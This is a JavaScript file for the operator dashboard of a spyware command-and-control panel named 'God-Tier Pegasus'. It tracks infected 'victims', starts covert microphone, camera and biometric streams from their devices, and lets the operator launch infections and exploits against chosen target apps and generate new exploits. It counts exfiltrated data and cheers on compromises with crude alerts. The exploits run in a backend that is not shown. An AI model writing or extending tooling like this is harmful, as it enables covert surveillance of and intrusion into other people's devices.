// God-Tier Pegasus Dashboard JavaScript

// Global variables
let victims = [];
let streams = [];
let exploits = [];
let statistics = {};

// Initialize dashboard
document.addEventListener('DOMContentLoaded', function() {
    console.log('🔥 God-Tier Pegasus Dashboard Initialized');
    
    // Load initial data
    loadVictims();
    loadStreams();
    loadExploits();
    loadStatistics();
    
    // Set up auto-refresh
    setInterval(refreshData, 30000); // Refresh every 30 seconds
    
    // Set up real-time updates
    setupRealTimeUpdates();
});

// Load victims data
async function loadVictims() {
    try {
        const response = await fetch('/api/victims');
        if (response.ok) {
            victims = await response.json();
            updateVictimsTable();
            updateStats();
        } else {
            console.error('Failed to load victims:', response.status);
        }
    } catch (error) {
        console.error('Error loading victims:', error);
    }
}

// Load streams data
async function loadStreams() {
    try {
        const response = await fetch('/api/streams');
        if (response.ok) {
            streams = await response.json();
            updateStreamsTable();
        } else {
            console.error('Failed to load streams:', response.status);
        }
    } catch (error) {
        console.error('Error loading streams:', error);
    }
}

// Load exploits data
async function loadExploits() {
    try {
        const response = await fetch('/api/exploits');
        if (response.ok) {
            exploits = await response.json();
            updateExploitsTable();
        } else {
            console.error('Failed to load exploits:', response.status);
        }
    } catch (error) {
        console.error('Error loading exploits:', error);
    }
}

// Load statistics
async function loadStatistics() {
    try {
        const response = await fetch('/api/statistics');
        if (response.ok) {
            statistics = await response.json();
            updateStatistics();
        } else {
            console.error('Failed to load statistics:', response.status);
        }
    } catch (error) {
        console.error('Error loading statistics:', error);
    }
}

// Update victims table
function updateVictimsTable() {
    const tbody = document.getElementById('victims-tbody');
    tbody.innerHTML = '';
    
    victims.forEach(victim => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>${victim.device_id}</td>
            <td>${victim.platform}</td>
            <td>${victim.app_used}</td>
            <td>${formatDate(victim.first_seen)}</td>
            <td>${formatDate(victim.last_seen)}</td>
            <td><span class="status-${victim.status}">${victim.status}</span></td>
            <td>
                <button class="action-button stream" onclick="streamData('${victim.device_id}', 'mic')">🎤 Mic</button>
                <button class="action-button stream" onclick="streamData('${victim.device_id}', 'camera')">📷 Camera</button>
                <button class="action-button stream" onclick="streamData('${victim.device_id}', 'biometrics')">👤 Bio</button>
                <button class="action-button" onclick="updateVictimStatus('${victim.device_id}', 'inactive')">🛑 Stop</button>
            </td>
        `;
        tbody.appendChild(row);
    });
}

// Update streams table
function updateStreamsTable() {
    const tbody = document.getElementById('streams-tbody');
    tbody.innerHTML = '';
    
    streams.forEach(stream => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>${stream.device_id}</td>
            <td>${stream.type}</td>
            <td>${formatDate(stream.timestamp)}</td>
            <td>${formatBytes(stream.size)}</td>
            <td>
                <button class="action-button" onclick="viewStream('${stream.device_id}', '${stream.type}')">👁️ View</button>
                <button class="action-button" onclick="downloadStream('${stream.device_id}', '${stream.type}')">⬇️ Download</button>
            </td>
        `;
        tbody.appendChild(row);
    });
}

// Update exploits table
function updateExploitsTable() {
    const tbody = document.getElementById('exploits-tbody');
    tbody.innerHTML = '';
    
    exploits.forEach(exploit => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>${exploit.name}</td>
            <td>${exploit.target_app}</td>
            <td>${exploit.exploit_type}</td>
            <td>${(exploit.success_rate * 100).toFixed(1)}%</td>
            <td>${exploit.last_used ? formatDate(exploit.last_used) : 'Never'}</td>
            <td>
                <button class="action-button exploit" onclick="useExploit('${exploit.id}')">🔥 Use</button>
                <button class="action-button" onclick="viewExploit('${exploit.id}')">👁️ View</button>
            </td>
        `;
        tbody.appendChild(row);
    });
}

// Update statistics
function updateStatistics() {
    document.getElementById('active-infections').textContent = statistics.database_stats?.active_victims || 0;
    document.getElementById('data-streams').textContent = statistics.database_stats?.total_streams || 0;
    document.getElementById('exploits-ready').textContent = statistics.exploit_stats?.total_exploits || 0;
    document.getElementById('data-exfiltrated').textContent = formatBytes(statistics.database_stats?.total_data_size || 0);
    
    document.getElementById('total-infections').textContent = statistics.database_stats?.total_victims || 0;
    document.getElementById('commands-executed').textContent = statistics.database_stats?.total_commands || 0;
    document.getElementById('active-sessions').textContent = statistics.database_stats?.active_sessions || 0;
    document.getElementById('server-uptime').textContent = statistics.server_uptime || 'Running';
}

// Update stats
function updateStats() {
    document.getElementById('active-infections').textContent = victims.length;
}

// Infect target
async function infectTarget() {
    const targetId = document.getElementById('target-id').value;
    const targetApp = document.getElementById('target-app').value;
    const exploitType = document.getElementById('exploit-type').value;
    
    if (!targetId) {
        alert('Please enter a target ID');
        return;
    }
    
    const button = document.getElementById('infect-button');
    const originalText = button.textContent;
    button.textContent = '🔥 Infecting...';
    button.disabled = true;
    
    try {
        const response = await fetch('/api/infect', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                target_id: targetId,
                app: targetApp,
                exploit_type: exploitType
            })
        });
        
        if (response.ok) {
            const result = await response.json();
            alert(`🎯 Target's fucked, your majesty! Exploit used: ${result.exploit_used}`);
            
            // Clear form
            document.getElementById('target-id').value = '';
            
            // Refresh data
            refreshData();
        } else {
            const error = await response.json();
            alert(`❌ Infection failed: ${error.error}`);
        }
    } catch (error) {
        console.error('Error infecting target:', error);
        alert('❌ Infection failed: Network error');
    } finally {
        button.textContent = originalText;
        button.disabled = false;
    }
}

// Stream data from victim
async function streamData(deviceId, streamType) {
    try {
        const response = await fetch(`/api/stream/${deviceId}/${streamType}`);
        if (response.ok) {
            const result = await response.json();
            alert(`📡 Streaming ${streamType} from ${deviceId}`);
            
            // Open stream in new window
            window.open(`/api/stream/${deviceId}/${streamType}`, '_blank');
        } else {
            alert('❌ Failed to start stream');
        }
    } catch (error) {
        console.error('Error streaming data:', error);
        alert('❌ Stream failed: Network error');
    }
}

// Update victim status
async function updateVictimStatus(deviceId, status) {
    try {
        const response = await fetch(`/api/victim/${deviceId}/status`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ status: status })
        });
        
        if (response.ok) {
            alert(`✅ Updated ${deviceId} status to ${status}`);
            refreshData();
        } else {
            alert('❌ Failed to update victim status');
        }
    } catch (error) {
        console.error('Error updating victim status:', error);
        alert('❌ Status update failed: Network error');
    }
}

// View stream
function viewStream(deviceId, streamType) {
    window.open(`/api/stream/${deviceId}/${streamType}`, '_blank');
}

// Download stream
function downloadStream(deviceId, streamType) {
    const link = document.createElement('a');
    link.href = `/api/stream/${deviceId}/${streamType}?download=true`;
    link.download = `${deviceId}_${streamType}_${Date.now()}.bin`;
    link.click();
}

// Use exploit
async function useExploit(exploitId) {
    try {
        const response = await fetch(`/api/exploits/${exploitId}/use`, {
            method: 'POST'
        });
        
        if (response.ok) {
            alert('🔥 Exploit activated successfully!');
            refreshData();
        } else {
            alert('❌ Failed to activate exploit');
        }
    } catch (error) {
        console.error('Error using exploit:', error);
        alert('❌ Exploit activation failed: Network error');
    }
}

// View exploit
function viewExploit(exploitId) {
    const exploit = exploits.find(e => e.id === exploitId);
    if (exploit) {
        alert(`Exploit: ${exploit.name}\nTarget: ${exploit.target_app}\nType: ${exploit.exploit_type}\nSuccess Rate: ${(exploit.success_rate * 100).toFixed(1)}%`);
    }
}

// Refresh data
function refreshData() {
    console.log('🔄 Refreshing data...');
    loadVictims();
    loadStreams();
    loadExploits();
    loadStatistics();
}

// Cleanup old data
async function cleanupOldData() {
    if (confirm('Are you sure you want to cleanup old data?')) {
        try {
            const response = await fetch('/api/cleanup', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ days: 30 })
            });
            
            if (response.ok) {
                const result = await response.json();
                alert(`✅ Cleanup completed: ${result.cleaned_streams} streams, ${result.cleaned_exploits} exploits`);
                refreshData();
            } else {
                alert('❌ Cleanup failed');
            }
        } catch (error) {
            console.error('Error cleaning up data:', error);
            alert('❌ Cleanup failed: Network error');
        }
    }
}

// Backup database
async function backupDatabase() {
    try {
        const response = await fetch('/api/backup', {
            method: 'POST'
        });
        
        if (response.ok) {
            const result = await response.json();
            alert(`✅ Database backed up to: ${result.backup_path}`);
        } else {
            alert('❌ Backup failed');
        }
    } catch (error) {
        console.error('Error backing up database:', error);
        alert('❌ Backup failed: Network error');
    }
}

// Generate new exploit
async function generateNewExploit() {
    try {
        const response = await fetch('/api/exploits/generate', {
            method: 'POST'
        });
        
        if (response.ok) {
            const result = await response.json();
            alert(`🧬 New exploit generated: ${result.exploit_name}`);
            refreshData();
        } else {
            alert('❌ Failed to generate new exploit');
        }
    } catch (error) {
        console.error('Error generating new exploit:', error);
        alert('❌ Exploit generation failed: Network error');
    }
}

// Setup real-time updates
function setupRealTimeUpdates() {
    // Simulate real-time updates
    setInterval(() => {
        // Update timestamps
        updateStatistics();
    }, 5000);
}

// Utility functions
function formatDate(dateString) {
    if (!dateString) return 'Never';
    const date = new Date(dateString);
    return date.toLocaleString();
}

function formatBytes(bytes) {
    if (bytes === 0) return '0 B';
    const k = 1024;
    const sizes = ['B', 'KB', 'MB', 'GB', 'TB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
}

// Keyboard shortcuts
document.addEventListener('keydown', function(event) {
    // Ctrl+R or F5 to refresh
    if ((event.ctrlKey && event.key === 'r') || event.key === 'F5') {
        event.preventDefault();
        refreshData();
    }
    
    // Ctrl+I to infect
    if (event.ctrlKey && event.key === 'i') {
        event.preventDefault();
        document.getElementById('target-id').focus();
    }
    
    // Ctrl+E to view exploits
    if (event.ctrlKey && event.key === 'e') {
        event.preventDefault();
        document.getElementById('exploits-table').scrollIntoView();
    }
});

// Error handling
window.addEventListener('error', function(event) {
    console.error('Dashboard error:', event.error);
});

// Network status monitoring
window.addEventListener('online', function() {
    console.log('🌐 Network connection restored');
    refreshData();
});

window.addEventListener('offline', function() {
    console.log('🌐 Network connection lost');
});

// Export functions for global access
window.infectTarget = infectTarget;
window.streamData = streamData;
window.updateVictimStatus = updateVictimStatus;
window.viewStream = viewStream;
window.downloadStream = downloadStream;
window.useExploit = useExploit;
window.viewExploit = viewExploit;
window.refreshData = refreshData;
window.cleanupOldData = cleanupOldData;
window.backupDatabase = backupDatabase;
window.generateNewExploit = generateNewExploit;